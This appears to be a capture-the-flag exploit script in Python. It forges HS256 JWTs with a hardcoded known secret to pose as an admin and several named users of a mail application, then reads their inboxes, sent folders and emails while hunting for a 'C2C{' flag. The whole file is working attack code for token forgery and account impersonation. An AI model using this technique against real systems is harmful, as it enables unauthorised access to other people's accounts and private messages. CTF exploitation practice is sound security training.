#!/usr/bin/env python3
import sys, time, json, hmac, hashlib, base64, re, secrets
from html import unescape

try:
    import requests
except Exception:
    print("[!] Missing dependency: requests", file=sys.stderr)
    sys.exit(1)


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def sign_jwt_hs256(secret: str, payload: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    h_b64 = b64url(json.dumps(header, separators=(",", ":")).encode())
    p_b64 = b64url(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{h_b64}.{p_b64}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    s_b64 = b64url(sig)
    return f"{h_b64}.{p_b64}.{s_b64}"


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else "http://challenges.1pc.tf:23284"
    print(f"[i] Target: {target}\n")
    
    jwt_secret = "ec48a2d2ea1e434daf474bf0c23a11d1a14509001592a7f66afa327d5fc4f198"
    print(f"[+] Using known JWT secret: {jwt_secret[:32]}...")
    
    s = requests.Session()
    s.headers.update({"User-Agent": "corpmail-exploit/2.0"})
    
    users_to_check = [
        (1, "admin", True),
        (4, "mike.wilson", False),
        (2, "john.doe", False),
        (3, "jane.smith", False),
        (5, "sarah.jones", False),
    ]
    
    for user_id, username, is_admin in users_to_check:
        print(f"\n{'='*60}")
        print(f"[+] Checking user: {username} (ID: {user_id}, Admin: {is_admin})")
        print('='*60)
        
        forged_token = sign_jwt_hs256(jwt_secret, {
            "user_id": user_id,
            "username": username,
            "is_admin": is_admin,
            "exp": int(time.time()) + 86400,
        })
        print(f"[+] Forged JWT: {forged_token[:50]}...")
        
        print(f"[+] Accessing inbox for {username}...")
        if is_admin:
            r = s.get(f"{target}/admin/inbox", cookies={"token": forged_token})
        else:
            r = s.get(f"{target}/inbox", cookies={"token": forged_token})
        
        if r.status_code != 200:
            print(f"[-] Failed to access inbox: HTTP {r.status_code}")
            continue
        
        email_links = re.findall(r"window.location='(/email/(\d+))'", r.text)
        if is_admin:
            admin_email_links = re.findall(r"href='(/admin/email/(\d+))'", r.text)
            email_links.extend([(f"/admin/email/{eid}", eid) for _, eid in admin_email_links])
        
        print(f"[+] Found {len(email_links)} emails in inbox")
        
        if len(email_links) == 0:
            print(f"[+] Checking sent folder for {username}...")
            if is_admin:
                r = s.get(f"{target}/admin/sent", cookies={"token": forged_token})
            else:
                r = s.get(f"{target}/sent", cookies={"token": forged_token})
            
            email_links = re.findall(r"window.location='(/email/(\d+))'", r.text)
            if is_admin:
                admin_email_links = re.findall(r"href='(/admin/email/(\d+))'", r.text)
                email_links.extend([(f"/admin/email/{eid}", eid) for _, eid in admin_email_links])
            
            print(f"[+] Found {len(email_links)} emails in sent folder")
        
        for path, email_id in email_links:
            print(f"\n[+] Reading email ID: {email_id}")
            r = s.get(f"{target}{path}", cookies={"token": forged_token})
            
            subj_match = re.search(r'<h1 class="email-subject">(.*?)</h1>', r.text, re.S)
            if subj_match:
                subject = re.sub(r"<.*?>", "", unescape(subj_match.group(1))).strip()
                print(f"    Subject: {subject}")
            
            if "C2C{" in r.text:
                print(f"\n{'*'*60}")
                print(f"[!!!] FLAG FOUND IN EMAIL {email_id}!")
                print(f"{'*'*60}\n")
                
                flag_match = re.search(r"C2C\{[^}]+\}", r.text)
                if flag_match:
                    flag = flag_match.group(0)
                    print(f"FLAG: {flag}\n")
                    
                    body_match = re.search(r"<pre>(.*?)</pre>", r.text, re.S)
                    if body_match:
                        body = re.sub(r"<.*?>", "", unescape(body_match.group(1))).strip()
                        print(f"Email Body:\n{body}\n")
                    
                    return
    
    print("\n[-] Flag not found in any accessible emails!")


if __name__ == "__main__":
    main()